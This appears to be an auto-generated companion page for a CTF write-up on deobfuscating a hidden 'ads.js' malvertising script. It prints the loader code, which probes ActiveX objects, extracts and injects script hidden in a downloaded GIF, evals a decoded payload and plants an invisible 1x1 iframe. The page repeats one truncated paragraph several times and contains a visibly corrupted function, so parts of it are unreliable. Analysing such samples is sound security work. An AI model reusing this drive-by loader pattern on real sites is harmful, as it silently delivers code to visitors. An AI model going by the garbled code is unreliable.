# offensive 400

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-2BAEBA3AE08FE41E`
> Repository: p4-team/ctf
> Original path: 2016-07-30-trendmicro/offensive_400/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-07-30-trendmicro/offensive_400/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2016 07 30 Trendmicro
**Difficulty:** 

## Description

ENG PL Challenge starts on webpage which doesn't contain anything (or it looks like this). But after looking at the source code we spot interesting javacript file (named "ads.js"). After deobfuscation it looked like this: The file was bigger than that, but rest of file wasn't interesting. And I removed licence checking (with function 'licenseRequest'), because it wasn't letting me through. By the way, this code could work only under IE (because of ActiveXObject use). Either way we can see that finally element is created, and some decrypted data is put into it (gif is downloaded from fixed path, and than data is extracted from it). I tried to decrypt that gif "manually" with python at first,

## Concept

ENG PL Challenge starts on webpage which doesn't contain anything (or it looks like this). But after looking at the source code we spot interesting javacript file (named "ads.js"). After deobfuscation it looked like this: The file was bigger than that, but rest of file wasn't interesting. And I removed licence checking (with function 'licenseRequest'), because it wasn't letting me through. By the way, this code could work only under IE (because of ActiveXObject use). Either way we can see that finally element is created, and some decrypted data is put into it (gif is downloaded from fixed path, and than data is extracted from it). I tried to decrypt that gif "manually" with python at first,

## Objective

Reproduce the documented solution for offensive 400 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Offensive 400 (Offensive, 400p)
- Offensive 400 (Offensive, 400p) (command 2)
- Offensive 400 (Offensive, 400p) (command 3)

## Tools

python, strings, file

## Phases

### analysis: Offensive 400 (Offensive, 400p)

ENG PL Challenge starts on webpage which doesn't contain anything (or it looks like this). But after looking at the source code we spot interesting javacript file (named "ads.js"). After deobfuscation it looked like this: The file was bigger than that, but rest of file wasn't interesting. And I removed licence checking (with function 'licenseRequest'), because it wasn't letting me through. By the way, this code could work only under IE (because of ActiveXObject use). Either way we can see that f

```javascript
var mnt = function() {
	window.host = location.host;
	window.scheme = 'http://';
	window.getLicenseUrl = function() {
		console.log('getting lic url')
		var ax = document.getElementsByTagName('img');
		for (var i = 0; i < ax.length; i++) {
			if (-1 < ax[i].src.indexOf(host)) {
				return "http://" + host + "/images/creature.html?adv=900485&o=7927932&m=844431838&creature=629999&yf=INfzIJzt9bRSOkjD&click=${CLICK_URL_ENC}&type=js&pub=openxnat_1569894390&ord=1450370740864";
			}
		}
	};
	callbackOnLoad = function() {
		console.log('callback');
		var ax = xtr.responseText,
			mn = '/1/',
			cm = '%';
		var data = unescape(ax.substr(3 + ax.indexOf(mn)).replace(/[\S]{3}/g, function(b) {
			return cm + String.fromCharCode(b.charCodeAt(1) ^ ((scheme.length+1) * 6)) + b[2];
		}));
		var sta = document.createElement('sc' + 'rip' + 't');
		sta.innerHTML = data;
		document.body.appendChild(sta);
	};
	licenseRequest = function(command) {
		try {
			console.log('lic request');
			new ActiveXObject(command).GetLicenseFromURL([], getLicenseUrl().replace(scheme, 'http://'))
		} catch (et) {
			return et.number + ''
		}
	};
	suspicious = function() {
		with (xtr = (window.XDomainRequest && (new XDomainRequest) || (new XMLHttpRequest)))
			open('get', scheme + host + '/images/9J2bkcUJHUTTnOmcd56DXVmz.gif' + '?t=' + (new Date).getTime() + '&id=M8XIgp9526a9'), onload = callbackOnLoad, send()
	};
	document.security && 1 && suspicious();
};
mnt();
```

### analysis: Offensive 400 (Offensive, 400p) (command 2)

ENG PL Challenge starts on webpage which doesn't contain anything (or it looks like this). But after looking at the source code we spot interesting javacript file (named "ads.js"). After deobfuscation it looked like this: The file was bigger than that, but rest of file wasn't interesting. And I removed licence checking (with function 'licenseRequest'), because it wasn't letting me through. By the way, this code could work only under IE (because of ActiveXObject use). Either way we can see that f

```javascript
function getA(key) {
	return "3789d132";
}
function getB(key) {
	return "111780a7";
}
function getC(key) {
	return "fbff29";
}
function getD(key) {
	return "b2914faca2";
}

function main(func, idToProcess) {
    func(idToProcess)
}
var LvPmn, BisnmljH, window, JEUMZ;

gWRqmBVp = 'd';

var realMain = 
	(function(idToProcess) {
        TOu8g = kode;
        UA = 'asdfasdfasdf';
        if ((/(MSIE\ [0-7]\.\d+)/).test(UA)) {
            TOu8g = TOu8g.slice(0, -1);
        }
        TOu8g = TOu8g['replace'](/\s/g, '');
        plZla = kfSH(TOu8g, LvPmn);

        delete TOu8g;
        TOu8g = "";
        eval(plZla);
    });
LvPmn = 'oXUX5XqXRXoXGXfX';

function kfSH(YP, sr4ze) {
	var YLvEoLp = "";
	for (var i = 0; i > 8 & 255, SKOx >> 16 & 255, SKOx >> 24 & 255);
    return nojMia;
}

main(realMain, 'oU5qRoGfenAszlAOKYBE')
```

### analysis: Offensive 400 (Offensive, 400p) (command 3)

ENG PL Challenge starts on webpage which doesn't contain anything (or it looks like this). But after looking at the source code we spot interesting javacript file (named "ads.js"). After deobfuscation it looked like this: The file was bigger than that, but rest of file wasn't interesting. And I removed licence checking (with function 'licenseRequest'), because it wasn't letting me through. By the way, this code could work only under IE (because of ActiveXObject use). Either way we can see that f

```javascript
if (document.referrer != "") {
    var iframe = document.createElement("iframe");
    iframe.src = "depress-choose-opportunity-staircase.html";
    iframe.frameBorder = 0;
    iframe.width = "1";
    iframe.height = "1";
    document.body.appendChild(iframe);
};
```

## Source

- Repository: `p4-team/ctf`
- Path: `2016-07-30-trendmicro/offensive_400/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2016-07-30-trendmicro/offensive_400/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
